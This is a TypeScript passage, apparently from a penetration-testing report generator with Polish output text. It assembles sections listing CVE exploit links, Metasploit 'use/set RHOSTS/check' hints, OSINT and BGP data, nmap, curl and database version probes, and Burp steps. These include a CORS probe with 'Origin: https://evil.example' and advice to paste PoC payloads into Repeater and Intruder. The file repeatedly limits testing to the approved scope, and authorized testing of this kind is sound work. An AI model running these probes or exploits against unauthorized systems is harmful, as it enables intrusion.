    vulns.push(`\n✅ Checklist dopasowania exploita (przed użyciem PoC): 1) wersja potwierdzona bannerem i plikiem źródłowym (changelog/readme); 2) przedział podatnych wersji w PoC obejmuje wykrytą wersję; 3) platforma/architektura zgodna; 4) test w labie/stagingu; 5) na produkcji tylko nieinwazyjny dowód (wersja/echo) i zapis odpowiedzi.`);
    {
      const verifiedLines = top.slice(0, 6).map(c => {
        const links = f.exploitPoCs?.[c.id.toUpperCase()] || [];
        if (!links.length) return `${esc(c.id)}: brak zweryfikowanego bezpośredniego PoC w tym skanie (opis podatności powyżej; ręcznie: searchsploit ${esc(c.id)} · msfconsole: search cve:${esc(cveNumber(c.id))}  · use MODUŁ ; set RHOSTS ${esc(f.hostname || f.ip || "<cel>")} ; check · nuclei -u <URL> -id ${esc(c.id)}).\n  Jak testować: ${esc(cveTestHint(c))}`;
        const hasMsf = links.some(l => l.source.startsWith("Metasploit"));
        const pocTokens = links.flatMap(l => l.label.toLowerCase().split(/[^a-z0-9_]+/)).filter(w => w.length >= 5).sort((a, b) => b.length - a.length);
        const prodTok = pocTokens.find(w => !["exploit", "module", "github", "rapid7", "packetstorm", "metasploit"].includes(w)) || [...`${c.title || ""}`.toLowerCase().split(/[^a-z0-9_]+/), ...(f.cpes || []).flatMap(cpe => { const parsed = parseCpe(cpe); return parsed ? parsed.product.toLowerCase().split(/[^a-z0-9]+/) : []; }), ...(f.technologies || []).flatMap(t => t.name.toLowerCase().split(/[^a-z0-9]+/))].find(w => w.length >= 4) || c.id.toLowerCase();
        const srcNames = [...new Set(links.map(l => l.source))].join(", ");
        const msfLink = links.find(l => l.source.startsWith("Metasploit (GitHub)"));
        const hintLine = msfLink ? `\n  Podpowiedź: MSF${msfUseHint(msfLink.url, f.hostname || f.ip, c.id)} · źródła: ${esc(srcNames)}` : hasMsf ? `\n  Podpowiedź: moduł MSF na liście powyżej · źródła: ${esc(srcNames)}` : `\n  Podpowiedź: brak modułu MSF dla tego CVE (zweryfikowano drzewo frameworka) — zacznij od pobranego PoC powyżej; opcjonalnie w konsoli: search cve:${esc(cveNumber(c.id))}  (następnie use MODUŁ ; set RHOSTS ${esc(f.hostname || f.ip || "CEL")} ; check) · źródła: ${esc(srcNames)}`;
        const matchedApps = cveMatchedAppsHtml(f, c.id);
        const matchedLine = matchedApps ? `\n  🎯 ${matchedApps}` : "";
        return `${esc(c.id)} (✅ ${links.length} bezpośrednich, istniejących stron):\n${links.slice(0, 6).map(l => `  • [${esc(l.source)}] ${linkHtml(exploitDownloadHref(l.url), l.label)}${l.note ? ` — ${esc(l.note)}` : ""}${l.versionMatch ? " · 🎯 prawdopodobnie dla tej wersji" : ""}${msfUseHint(l.url, f.hostname || f.ip)} · ${esc(burpTipFor(l, `${c.title || ""} ${(c.description || "").slice(0, 300)}`))}`).join("\n")}${hintLine}\n  Jak testować (klasa błędu — ${esc(String(c.cwe || c.severity || "ogólna"))}): ${esc(cveTestHint(c))}${matchedLine}`;
      }).join("\n");
      const srcCounts = new Map<string, number>();
      for (const links of Object.values(f.exploitPoCs || {})) for (const l of links) srcCounts.set(l.source, (srcCounts.get(l.source) || 0) + 1);
      const srcLine = [...srcCounts.entries()].sort((a, b) => b[1] - a[1]).map(([src, n]) => `${src}: ${n}`).join(" · ");
      vulns.push(`\n✅ ZWERYFIKOWANE linki do exploitów (bezpośrednie strony PoC i moduły Metasploit, nie wyszukiwarki):${srcLine ? `\nŹródła w tym skanie: ${srcLine}` : ""}\n${verifiedLines}\n\nWykorzystanie: otwórz bezpośredni PoC/moduł dla CVE, dopasuj go do potwierdzonej wersji aplikacji; w Metasploit: use MODUŁ / set RHOSTS; w Burp: payload z PoC do Repeatera/Intrudera. Najpierw lab, potem nieinwazyjny dowód na celu.`);
    }
  } else if (f.cves?.length) vulns.push(`CVE: ${f.cves.slice(0, 30).join(", ")}${f.cves.length > 30 ? " …" : ""}`);
  if (f.kevCves?.length) vulns.push(`CISA KEV: ${f.kevCves.join(", ")}`);
  if (f.cves?.length || f.cpeCveCount) {
    const versionedTechs = uniq((f.technologies || []).filter(t => t.version).map(t => `${t.name} ${t.version}`));
    if (versionedTechs.length) vulns.push(`\n🎯 Wykryte wersje aplikacji (dopasuj zweryfikowane exploity powyżej do tych wersji): ${versionedTechs.slice(0, 12).join(", ")}`);
  }
  {
    const versionExploitBlock = appVersionExploitHtml(f, 12);
    if (versionExploitBlock) vulns.push(`\n🧨 Exploity i wyszukiwarki gotowych payloadów dla wykrytych wersji aplikacji (zweryfikowane pobrania + linki do Exploit-DB/Sploitus/Packet Storm/Rapid7/GitHub/Vulners/NVD):\n${versionExploitBlock}`);
  }
  if (vulns.length) vulns.push(`\n📖 Jak czytać CVE: CVSS = ciężkość błędu (nie = podatność celu); EPSS = prawdopodobieństwo eksploatacji w ciągu 30 dni (+ percentyl względem wszystkich CVE); KEV = potwierdzenie aktywnej eksploatacji w sieci — zawsze najwyższy priorytet; CWE = klasa błędu (MITRE) do grupowania poprawek; "PoC: TAK" oznacza exploit/PoC wskazany w referencjach CVE — nadal dopasuj go do wersji produktu na celu.`);
  if (vulns.length) add("Podatności i exploity", vulns.join("\n"), true);
  {
    const matrix = exploitMatrixHtml(f, 15);
    if (matrix) add("🧨 Exploit matrix — aplikacja/wersja → CVE → bezpośrednie pobrania PoC → wyszukiwarki → msfconsole", matrix, true);
  }

  const osint: string[] = [];
  if (f.otxPulses) osint.push(`OTX: ${f.otxPulses} pulsów${f.otxReputation !== undefined ? ` · reputacja ${f.otxReputation}` : ""}`);
  if (f.otxAdversaries?.length) osint.push(`OTX adwersarze: ${f.otxAdversaries.join(", ")}`);
  if (f.otxMalware?.length) osint.push(`OTX malware: ${f.otxMalware.join(", ")}`);
  if (f.otxTags?.length) osint.push(`OTX tagi: ${f.otxTags.slice(0, 30).join(", ")}`);
  if (f.otxHttpCount) osint.push(`OTX HTTP: ${f.otxHttpCount} portów${f.otxHttp?.length ? ` — ${f.otxHttp.slice(0, 6).map(e => `:${e.port}${e.server ? ` ${e.server}` : ""}${e.title ? ` „${e.title.slice(0, 30)}”` : ""}`).join(" · ")}` : ""}`);
  if (f.otxPopularity) osint.push(`OTX popularność: ${f.otxPopularity}`);
  if (f.otxFalsePositive?.length) osint.push(`OTX false positive: ${f.otxFalsePositive.join(" · ")}`);
  if (f.otxTypeCounts && Object.keys(f.otxTypeCounts).length) osint.push(`OTX typy IOC: ${Object.entries(f.otxTypeCounts).sort((a, b) => b[1] - a[1]).slice(0, 10).map(([t, n]) => `${t}: ${n}`).join(" · ")}`);
  if (f.otxPulseRange) osint.push(`OTX zakres pulsów: ${f.otxPulseRange}`);
  if (f.otxPassiveCount || f.otxUrlCount || f.otxMalwareCount) osint.push(`OTX zakres danych: ${[f.otxPassiveCount ? `passive DNS ${f.otxPassiveCount}` : "", f.otxUrlCount ? `URL ${f.otxUrlCount}` : "", f.otxMalwareCount ? `malware ${f.otxMalwareCount}` : ""].filter(Boolean).join(" · ")}`);
  if (f.otxAuthors?.length) osint.push(`OTX autorzy pulsów: ${f.otxAuthors.slice(0, 12).join(", ")}`);
  if (f.otxPulseDetails?.length) osint.push(`OTX pulsy — szczegóły (kontekst kampanii):\n${f.otxPulseDetails.slice(0, 8).map(pl => `- ${pl.name || pl.id || "puls"}${pl.author ? ` · autor ${pl.author}` : ""}${pl.created ? ` · ${pl.created.slice(0, 10)}` : ""}${pl.tlp ? ` · TLP:${pl.tlp}` : ""}${pl.tags?.length ? ` · tagi: ${pl.tags.slice(0, 6).join(", ")}` : ""}${pl.malware?.length ? ` · malware: ${pl.malware.slice(0, 4).join(", ")}` : ""}${pl.adversary ? ` · adwersarz: ${pl.adversary}` : ""}${pl.countries?.length ? ` · kraje: ${pl.countries.slice(0, 5).join(", ")}` : ""}${pl.attackIds?.length ? ` · ATT&CK: ${pl.attackIds.slice(0, 4).join(", ")}` : ""}`).join("\n")}${f.otxPulseDetails.length > 8 ? `\n… +${f.otxPulseDetails.length - 8} dalszych pulsów` : ""}`);
  if (f.bgpLgNextHops?.length) osint.push(`BGP next-hop (LG): ${f.bgpLgNextHops.slice(0, 10).join(", ")}`);
  if (f.otxCountries?.length || f.otxIndustries?.length) osint.push(`OTX kontekst: ${[f.otxCountries?.length ? `kraje ${f.otxCountries.slice(0, 8).join(", ")}` : "", f.otxIndustries?.length ? `branże ${f.otxIndustries.slice(0, 6).join(", ")}` : ""].filter(Boolean).join(" · ")}`);
  if (f.otxRelated?.length) osint.push(`OTX ATT&CK / referencje: ${f.otxRelated.map(r => `${r.label}: ${r.count}${r.sample.length ? ` (${r.sample.slice(0, 5).join(", ")})` : ""}`).join(" · ")}`);
  if (f.dnsblListed?.length) {
    const detailLines = (f.dnsblListedDetails || []).slice(0, 10).map(d => `${d.kind} ${d.target} — ${d.name}${d.codes.length ? ` [kody: ${d.codes.join(", ")}]` : ""}${d.meanings.length ? ` — ${d.meanings.join("; ")}` : ""}`);
    osint.push(`DNSBL: 🔴 ${f.dnsblListed.join(", ")}${f.dnsblScore !== undefined ? ` · indeks ${f.dnsblScore}/100` : ""}${detailLines.length ? `\n${detailLines.join("\n")}` : ""}${f.dnsblAdvice?.length ? `\n→ ${f.dnsblAdvice.slice(0, 3).join(" ")}` : ""}`);
  }
  else if (f.dnsblCounts) osint.push(`DNSBL: ${f.dnsblCounts.listed}/${f.dnsblCounts.total} list · czyste ${f.dnsblCounts.clear} · brak odpowiedzi ${f.dnsblCounts.unavailable}${f.dnsblScore !== undefined ? ` · indeks ${f.dnsblScore}/100` : ""}`);
  if (f.torRelay) osint.push(`Tor: ${f.torRelay}`);
  if ((f.spamAppears || 0) > 0) osint.push(`StopForumSpam: ${f.spamAppears} zgłoszeń spamu${f.spamFrequency !== undefined ? ` · częstotliwość ${f.spamFrequency}` : ""} — sygnał nadużyć formularzy/rejestracji, nie dowód podatności.`);
  if (f.bgpOrigins?.length) osint.push(`BGP originy: ${f.bgpOrigins.join(", ")}${f.bgpMoas ? " · ⚠️ MOAS" : ""}${f.bgpOriginChanges ? ` · zmiany: ${f.bgpOriginChanges}` : ""}`);
  if (f.bgpState) osint.push(`Stan BGP: ${f.bgpState.announced} ogłoszeń (A) · ${f.bgpState.withdrawn} wycofań (W) · ${f.bgpState.peers} peerów`);
  if (f.bgpPaths?.length) osint.push(`BGP ścieżki:\n${f.bgpPaths.slice(0, 12).map(p => `${p.path} · ${p.rrcs} RRC`).join("\n")}`);
  if (f.bgpUpstreams?.length) osint.push(`BGP upstreams: ${f.bgpUpstreams.slice(0, 15).join(", ")}`);
  if (f.bgpRecent) osint.push(`BGP zmiany (~2 dni): ${f.bgpRecent.announce} A · ${f.bgpRecent.withdraw} W · ${f.bgpRecent.total} zdarzeń${f.bgpRecent.last ? ` · ostatnio ${f.bgpRecent.last}` : ""}${f.bgpRecent.topPaths?.length ? `\nTop ścieżki: ${f.bgpRecent.topPaths.join(" · ")}` : ""}${f.bgpRecent.flapping?.length ? `\n⚠️ Flapping: ${f.bgpRecent.flapping.slice(0, 6).join(" · ")}` : ""}`);
  if (f.bgpOriginHolders?.length) osint.push(`BGP operatorzy originów: ${f.bgpOriginHolders.map(o => `${o.origin}${o.holder ? ` ${o.holder}` : ""}`).join(" · ")}`);
  if (f.bgpVisibility) osint.push(`BGP widoczność RIS: ${f.bgpVisibility.notSeeing}/${f.bgpVisibility.fullTable} peerów nie widzi prefiksu · ${f.bgpVisibility.probes} probe’ów`);
  if (f.bgpVisibility6) osint.push(`BGP widoczność IPv6: ${f.bgpVisibility6.notSeeing}/${f.bgpVisibility6.fullTable} peerów`);
  if (f.bgpRecent?.peers || f.bgpRecent?.prefixes) osint.push(`BGP źródła zmian: ${f.bgpRecent?.peers ?? "—"} peerów · ${f.bgpRecent?.prefixes ?? "—"} prefiksów${f.bgpRecent?.communities?.length ? ` · społeczności BGP: ${f.bgpRecent.communities.slice(0, 8).join(", ")}` : ""}`);
  if (f.bgpTimeline?.length) osint.push(`BGP timeline:\n${f.bgpTimeline.slice(0, 10).map(o => `${o.origin}: ${o.first?.slice(0, 10) || "?"} → ${o.last?.slice(0, 10) || "?"} · ${o.events} zdarzeń · ${o.prefixCount} prefiksów`).join("\n")}`);
  if (f.rpkiStatus) osint.push(`RPKI: ${f.rpkiStatus}${f.rpkiRoas?.length ? ` · ROA: ${f.rpkiRoas.slice(0, 4).join(", ")}` : ""}`);
  if (f.bgpLgLatest) osint.push(`BGP ostatnia obserwacja LG: ${f.bgpLgLatest}`);
  if (f.bgpLgOrigins?.length) osint.push(`BGP originy w LG: ${f.bgpLgOrigins.join(", ")}`);
  if (f.bgpOriginTimeline?.length) osint.push(`BGP okresy ogłaszania (chronologia):\n${f.bgpOriginTimeline.slice(0, 15).map(e => `${e.prefix} → ${e.origin} · ${e.start?.slice(0, 10) || "?"} → ${e.end?.slice(0, 10) || "obecnie"}`).join("\n")}`);
  if (f.bgpLgPeers?.length) osint.push(`Peery BGP (LG): ${f.bgpLgPeers.slice(0, 15).join(", ")}`);
  if (f.announcedPrefixCount) osint.push(`Prefiksy ASN: ${f.announcedPrefixCount}`);
  if (f.waybackUrls?.length) { const wbYears = f.waybackUrls.map(u => { const m = u.match(/\/web\/(\d{4})/); return m ? Number(m[1]) : 0; }).filter(Boolean); osint.push(`Wayback: ${f.waybackUrls.length} historycznych URL${wbYears.length ? ` (lata ${Math.min(...wbYears)}–${Math.max(...wbYears)})` : ""}`); }
  if (f.otxMalware?.length) osint.push(`Pentester (OTX malware): rodziny ${f.otxMalware.slice(0, 5).join(", ")} — to kontekst kampanii z pulsów, nie dowód infekcji tego hosta; potwierdź logami i ruchem wychodzącym.`);
  if (f.otxAdversaries?.length) osint.push(`Pentester (OTX adwersarze): ${f.otxAdversaries.slice(0, 4).join(", ")} — sprawdź, czy IOC (domeny/IP z pulsów) występują w logach celu.`);
  if (f.dnsblListed?.length) osint.push("Pentester (DNSBL): wpisy mówią o reputacji nadawcy/hostingu, nie o podatności usług — najpierw przyczyna (spam/kompromitacja), potem delistowanie osobno dla każdej listy z sekcji reputacji.");
  if (f.bgpMoas) osint.push("Pentester (BGP/MOAS): wiele originów prefiksu ustalisz u operatora i w RIPEstat/looking glass — planowana migracja ma inną wagę niż błąd routingu.");
  if (f.waybackUrls?.length) osint.push(`Pentester (Wayback): ${f.waybackUrls.length} historycznych URL-i — stare ścieżki/parametry (np. panele, debug) sprawdź, czy nadal odpowiadają (porównaj z archiwum), bez agresywnego fuzzingu.`);
  if (f.otxAuthors?.length) osint.push(`Pentester (autorzy pulsów OTX): ${f.otxAuthors.slice(0, 5).join(", ")} — kto pierwszy raportował te IOC; daty pulsów mówią, jak świeży jest sygnał (stary puls ≠ aktywne zagrożenie).`);
  if (f.otxRelated?.length) osint.push("Pentester (ATT&CK z OTX): techniki z pulsów użyj jako hipotez do sprawdzenia w logach (np. T1190/T1071), nie jako dowodu na tym hoście.");
  if (f.otxCountries?.length || f.otxIndustries?.length) osint.push("Pentester (kontekst geograficzny/branżowy OTX): kraje i branże z pulsów to profil kampanii, nie lokalizacja tego hosta — nie wnioskuj o właścicielu z samych pulsów.");
  if (f.otxHttp?.length) osint.push("Pentester (historia HTTP z OTX): historyczne porty/tytuły/banner porównaj z bieżącym nmap -sV — zmiana tytułu lub serwera może wskazywać migrację usługi; zweryfikuj, czy stare porty nadal odpowiadają.");
  if (osint.length) add("OSINT i reputacja", osint.join("\n"));

  const next: string[] = [];
  if (takeoverCount(f)) next.push(`Sprawdź dangling CNAME/NS (${takeoverCount(f)} kandydatów) i potwierdź własność usług hostingowych.`);
  if ((f.takeoverDetails || []).some(d => d.state === "confirmed")) next.push("Priorytet: potwierdzony takeover — odzyskaj zasób lub usuń rekord DNS.");
  if (f.corsIssues?.length) next.push("Popraw CORS: zawęź Allow-Origin, usuń wildcard przy credentials i nie ufaj Origin: null.");
  if (f.sriIssues?.length) next.push(`Dodaj SRI (integrity) dla zewnętrznych skryptów/CSS lub hostuj je lokalnie: ${f.sriIssues.slice(0, 6).join(", ")}.`);
  if (f.mixedContent?.length) next.push("Usuń mixed content — przenieś wszystkie zasoby i formularze na HTTPS.");
  if (f.passwordFormCacheIssue) next.push("Ustaw Cache-Control: no-store dla stron logowania i odpowiedzi z danymi uwierzytelniającymi.");
  if (f.htmlSecrets?.length) next.push(`Zweryfikuj ${f.htmlSecrets.length} potencjalnych sekretów/tokenów w HTML; prawdziwe klucze natychmiast rotuj i usuń z kodu.`);
  if (f.pageFindings?.some(p => /polem hasła|pola hasła/i.test(p) && /zewnętrzn/i.test(p))) next.push("Krytycznie: formularz z polem hasła wysyła dane do obcego hosta — sprawdź źródło HTML i action formularza.");
  if (f.pageFindings?.some(p => /<base href>/i.test(p))) next.push("Usuń zewnętrzny <base href> — może przekierowywać względne zasoby i formularze.");
  if (f.pageFindings?.some(p => /iframe|target="_blank"|autocomplete/i.test(p))) next.push("Uporządkuj ryzyka frontendu: rel=noopener, zaufane iframe, autocomplete=current-password, CSP form-action/frame-src.");
  if (f.eolStatus?.some(e => !e.supported)) next.push("Zaplanuj aktualizację/migrację wersji po End-of-Life i ogranicz ich ekspozycję.");
  if (f.wpChecks?.some(c => c.outdated)) next.push("Zaktualizuj nieaktualne wtyczki/motywy WordPress i sprawdź ich CVE (WPScan/NVD).");
  if (f.pageInfo?.sourceMaps?.length) next.push("Wyłącz publiczny dostęp do source maps na produkcji.");
  if (uniq((f.bgpOriginTimeline || []).map(e => e.origin)).length > 1) next.push("Wyjaśnij historyczne zmiany originu BGP — sprawdź, czy były planowane.");
  if ((f.formFindings || []).some(line => /GET|CSRF|action po HTTP|hasło w query/i.test(line))) next.push("Popraw formularze: POST + HTTPS dla haseł, token CSRF, walidacja serwerowa; nie loguj danych z query string.");
  if (/^invalid/i.test(f.rpkiStatus || "")) next.push("Wyjaśnij niezgodność RPKI (origin/maxLength) — sprawdź ROA i ogłoszenia BGP.");
  if (f.subdomainRisk && f.subdomainRisk.score >= 50) next.push(`Przejrzyj ryzyko subdomen (${f.subdomainRisk.score}/100): dangling CNAME, delegacje NS i panele.`);
  if (f.infoDisclosure?.length) next.push("Ukryj wersje i hosty wewnętrzne w nagłówkach (Server, X-Powered-By, X-Debug-Token, Via).");
  if (f.bgpVisibility && f.bgpVisibility.fullTable && f.bgpVisibility.notSeeing / f.bgpVisibility.fullTable > 0.2) next.push("Zweryfikuj ogłaszanie prefiksu i filtry BGP — prefiks nie jest widziany przez część peerów RIS.");
  if (f.zoneTransfer?.length) next.push("Ogranicz AXFR i usuń niepotrzebne rekordy z ujawnionej strefy.");
  if (f.openAdminPanels?.length) next.push("Zabezpiecz panele administracyjne: VPN/IP allowlist, MFA, silne hasła.");
  if (f.pageInfo?.endpoints?.length) next.push("Przetestuj autoryzację i walidację endpointów/API ujawnionych w JavaScript.");
  if (f.pageInfo?.forms) next.push("Sprawdź formularze pod kątem CSRF, walidacji serwerowej i rate limitingu.");
  if (f.cves?.length || f.cpeCveCount) next.push("Potwierdź wersje i ekspozycję usług z CVE; patchuj według KEV/CVSS/EPSS.");
  if (f.securityScore !== undefined && f.securityScore < 75) next.push("Wdróż brakujące nagłówki bezpieczeństwa i usuń osłabiające reguły CSP.");
  if (f.kevCves?.length) next.push("Priorytetowo załataj CVE z CISA KEV — są aktywnie wykorzystywane.");
  if (f.dnsblListed?.length) next.push("Wyjaśnij wpisy na blacklistach i zabezpiecz formularze oraz skrzynki e-mail.");
  if (f.riskyServices?.length) next.push("Ogranicz publiczny dostęp do ryzykownych usług (VPN, allowlista, uwierzytelnienie).");
  if (f.discoveredSubdomains?.length) next.push("Rozszerz rekonesans o nazwy z CT/OSINT i sprawdź ich własność oraz zapomniane usługi.");

  {
    const hostT = f.hostname || f.ip || "<host>";
    const termCmds: string[] = [];
    if (f.httpFinalUrl || f.webUrls?.length) termCmds.push(`Nagłówki/tytuł: curl -skI https://${hostT}/ · whatweb https://${hostT}/`);
    if (f.securityScore !== undefined) termCmds.push(`Security headers: curl -skI https://${hostT}/ | grep -iE 'content-security-policy|strict-transport-security|x-frame-options|set-cookie'`);
    if (f.corsIssues?.length) termCmds.push(`CORS: curl -skI -H "Origin: https://evil.example" https://${hostT}/ | grep -i access-control`);
    if (f.cookieIssues?.length) termCmds.push(`Cookies: curl -skI https://${hostT}/ | grep -i set-cookie`);
    if (f.zoneTransfer?.length) termCmds.push(`AXFR: dig AXFR @<NS z karty DNS> ${f.baseDomain || hostT}`);
    if (f.spfPolicy || f.dmarcPolicy) termCmds.push(`Poczta: dig +short TXT ${hostT} · dig +short TXT _dmarc.${f.baseDomain || hostT}`);
    termCmds.push(`TLS na żywo: openssl s_client -connect ${hostT}:443 -servername ${hostT} </dev/null | openssl x509 -noout -issuer -dates -ext subjectAltName`);
    if ((f.openPorts || []).length) termCmds.push(`Wersje usług: nmap -sV -Pn -p ${f.openPorts!.join(",")} ${hostT} (najpierw banner, potem dobór exploita)`);
    if (f.hostname || f.ip) {
      const baseT = f.baseDomain || f.hostname || "";
      termCmds.push(`DNS hosta: dig +short A ${hostT} · dig +short AAAA ${hostT} · dig +short CNAME ${hostT}`);
      if (baseT) termCmds.push(`DNS domeny: dig +short MX ${baseT} · dig +short TXT ${baseT} · dig +short NS ${baseT}`);
      termCmds.push(`HTTP tytuł strony: curl -sk https://${hostT}/ | grep -io '<title>[^<]*'`);
      termCmds.push(`Robots/well-known: curl -sk https://${hostT}/robots.txt · curl -sk https://${hostT}/.well-known/security.txt`);
      if ((f.openPorts || []).length) termCmds.push(`Szybki pełny skan portów (tylko RoE): nmap -Pn -p- --open --min-rate 1000 ${hostT}`);
    }
    if ((f.openPorts || []).includes(5432) || (f.portDetails || []).some(p9 => p9.port === 5432)) termCmds.push(`PostgreSQL wersja: nmap -sV -Pn -p 5432 ${hostT} — porównaj z progami CVE z sekcji Podatności (starsze CVE mają tam graniczne wersje poprawek)`);
    if ((f.openPorts || []).includes(3306)) termCmds.push(`MySQL wersja: nmap -sV -Pn -p 3306 ${hostT} · mysql -h ${hostT} -P 3306 -e "SELECT VERSION()" (bez hasła zobaczysz tylko błąd logowania z wersją serwera — nie zgaduj haseł)`);
    if ((f.openPorts || []).includes(6379)) termCmds.push(`Redis: redis-cli -h ${hostT} -p 6379 ping (PONG bez hasła = krytyczna ekspozycja)`);
    if ((f.openPorts || []).includes(27017)) termCmds.push(`MongoDB: mongosh --quiet "mongodb://${hostT}:27017" --eval "db.version()" (błąd uwierzytelnienia też pokazuje wersję serwera)`);
    if ((f.openPorts || []).includes(1433)) termCmds.push(`MSSQL wersja: nmap -sV -Pn -p 1433 ${hostT} · sqlcmd -S ${hostT},1433 -Q "SELECT @@VERSION" -l 5 (błąd logowania też pokazuje wersję — nie zgaduj haseł)`);
    if ((f.openPorts || []).includes(5984)) termCmds.push(`CouchDB: curl -s http://${hostT}:5984/ (wersja/uuid bez logowania; nie pobieraj baz danych)`);
    if ((f.openPorts || []).includes(9200)) termCmds.push(`Elasticsearch: curl -sk http://${hostT}:9200/ (info o klastrze bez logowania = wyciek; nie pobieraj indeksów)`);
    if ((f.openPorts || []).includes(8086)) termCmds.push(`InfluxDB: curl -s http://${hostT}:8086/ping (nagłówek X-Influxdb-Version z wersją; zapytania tylko w RoE)`);
    if ((f.openPorts || []).includes(7474)) termCmds.push(`Neo4j: curl -sk https://${hostT}:7474/ (discovery JSON bez logowania = wyciek informacji o usłudze)`);
    if ((f.openPorts || []).includes(9042)) termCmds.push(`Cassandra wersja: cqlsh -h ${hostT} -e "SELECT release_version FROM system.local" (błąd uwierzytelnienia też pokazuje wersję — nie zgaduj haseł)`);
    if (termCmds.length) add("⌨️ Komendy terminalowe (curl/dig/openssl/nmap)", termCmds.join("\n") + "\nWykonuj tylko w zatwierdzonym zakresie; kolejność: odczyt (banner/nagłówki/cert) → potwierdzenie wersji → dopiero testy z PoC.");
  }
  const burp: string[] = [];
  burp.push("0. Zakres: Target → Scope → Add (host/IP celu) i włącz Scope control — Burp nie będzie proxy'ował ruchem spoza zakresu. Potem Proxy → HTTP history: wyślij wszystkie żądania do celu z tego skanowania (host/URL z kart powyżej). Zaznacz kolorem żądania do: CVE/KEV, paneli admin, formularzy logowania i endpointów API.");
  if (f.technologies?.some(t => t.version)) burp.push(`2. Wersje z bannerów (${uniq((f.technologies || []).filter(t => t.version).map(t => `${t.name} ${t.version}`)).slice(0, 8).join(", ")}): porównaj nagłówki Server/X-Powered-By z HTTP history, a potem linki „Exploity dla wersji” w sekcji Podatności.`);
  if (f.cves?.length || f.cveDetails?.length) burp.push("3. CVE/KEV: dla każdego CVE pobierz PoC (Exploit-DB/GitHub/Packet Storm powyżej), wklej payload do Repeatera w miejsce parametru wskazanego w exploicie; Intruder — tylko na parametrze z PoC i z małą listą, na kopii/stagingu jeśli to możliwe.");
  if (f.pageInfo?.endpoints?.length) burp.push(`4. Endpointy z JS (${f.pageInfo.endpoints.length}): Target → Site map → wyślij każdy endpoint do Repeatera; testuj autoryzację (zmień/usuwaj token), IDOR (zmień ID obiektu) i metody PUT/DELETE tylko, gdy zakres testu to dopuszcza.`);
  if (f.pageInfo?.forms) burp.push(`5. Formularze (${f.pageInfo.forms}): Intercept wysyłki — sprawdź HTTPS, token CSRF, metodę POST dla haseł i walidację po stronie serwera (Repeater: usuń/zmień pole, porównaj błędy).`);
  if (f.corsIssues?.length) burp.push("6. CORS: Repeater — zmień Origin na https://evil.example; jeśli odpowiedź odbija ACAO z ACAC=true dla obcego Originu, to potwierdzony problem.");
  if (f.cookieIssues?.length) burp.push("7. Cookies: Target → HTTP history → Cookies; sprawdź Secure/HttpOnly/SameSite/Prefix i rotację sesji po logowaniu (porównaj cookie przed/po w Repeaterze).");
  if (f.httpMethods?.length) burp.push(`8. Metody HTTP (${f.httpMethods.join(", ")}): Repeater — wyślij OPTIONS, a potem TRACE/PUT/DELETE na spokojny zasób; porównaj statusy z GET (${f.httpMethods.join("/")}).`);
  if (f.openAdminPanels?.length) burp.push(`9. Panele (${f.openAdminPanels.slice(0, 6).join(", ")}): Intercept logowania, sprawdź MFA/politykę haseł; nie wykonuj brute-force/MFA-bypass bez pisemnej zgody właściciela.`);
  if (f.securityScore !== undefined && f.securityScore < 75) burp.push(`10. Nagłówki: ocena ${f.securityScore}% — sprawdź brakujące (${(f.securityHeadersMissing || []).slice(0, 6).join(", ")}) w odpowiedziach z HTTP history; nagłówki bezpieczeństwa oceniaj passywnie, bez payloadów.`);
  if (f.htmlSecrets?.length) burp.push("11. Sekrety z HTML: przeszukaj HTTP history po fragmencie sekretu (filtr), aby zobaczyć, które odpowiedzi go ujawniają; prawdziwy klucz rotuj natychmiast — Burp służy tylko do korelacji, nie do używania cudzego klucza.");
  if (f.sriIssues?.length) burp.push(`12. SRI: hosty bez integrity (${f.sriIssues.slice(0, 6).join(", ")}) — w Site map sprawdź te skrypty; przy ich podmianie przeglądarka wykona dowolny JS, więc traktuj priorytetowo.`);
  if (f.pageInfo?.endpoints?.length) burp.push("Blind/OOB: Burp Collaborator — dla parametrów URL/plik/host w endpointach użyj adresu Collaborator jako wartości; callback DNS/HTTP potwierdzi SSRF/XXE/blind injection bez zgadywania odpowiedzi.");
  if (f.pageInfo?.endpoints?.length || f.cookieIssues?.length) burp.push("Autoryzacja/tokeny: zaloguj się dwoma kontami testowymi (jeśli RoE pozwala); w Repeaterze podmieniaj token/cookie użytkownika A na żądania B i odwrotnie (IDOR/BOLA) — porównaj status i dane. Bez drugiego konta ogranicz się do usunięcia tokenu (test wymuszenia uwierzytelnienia).");
  if (f.corsIssues?.length) burp.push(`Szablon testu CORS (wklej Raw do Repeatera, zamień ścieżkę na prawdziwy endpoint):\nGET / HTTP/1.1\nHost: ${f.hostname || f.ip || "<host>"}\nOrigin: https://evil.example\nConnection: close\n\nWynik podatny: Access-Control-Allow-Origin: https://evil.example oraz Access-Control-Allow-Credentials: true`);
  if (f.httpMethods && f.httpMethods.length > 1) burp.push(`Szablon testu metod (Repeater, spokojny endpoint):\nOPTIONS / HTTP/1.1\nHost: ${f.hostname || f.ip || "<host>"}\nConnection: close\n\nPorównaj nagłówek Allow ze stanem dla GET; TRACE/PUT/DELETE testuj tylko w zatwierdzonym zakresie.`);
  if (Object.values(f.exploitPoCs || {}).some(ls => ls.some(l => l.source.startsWith("Metasploit")))) burp.push("Moduły MSF z sekcji „Podatności i exploity”: w msfconsole wykonaj `use <moduł>` z dopisku przy linku, `set RHOSTS <cel>`, `check`; opcjonalnie skieruj ruch modułu przez proxy Burpa (opcje proxy w module) i podejrzyj dokładne żądania w Proxy → HTTP history jako dowód.");
  if (Object.values(f.exploitPoCs || {}).some(ls => ls.some(l => l.source.startsWith("Exploit-DB")))) burp.push("Exploit-DB (bezpośrednie wpisy): otwórz wpis, skopiuj body/parametry payloadu do Burp Repeatera dokładnie jak w PoC; Intruder (Sniper) tylko na parametrze wskazanym w PoC i z małą listą — najpierw lab/staging, potem nieinwazyjny dowód.");
  burp.push("Słownik Burpa po ludzku: Proxy = podgląd i przechwycenie ruchu między przeglądarką a celem; Intercept = zatrzymanie żądania do edycji przed wysłaniem; Repeater = ręczne wysyłanie jednego żądania po zmianie (np. payloadu z PoC); Intruder = seria żądań z listy (używaj tylko małych list payloadów z PoC i tylko w RoE); Collaborator = detektor wywołań zwrotnych dla błędów niewidocznych w odpowiedzi (SSRF/XXE); Site map = mapa odkrytych URL-i celu.");
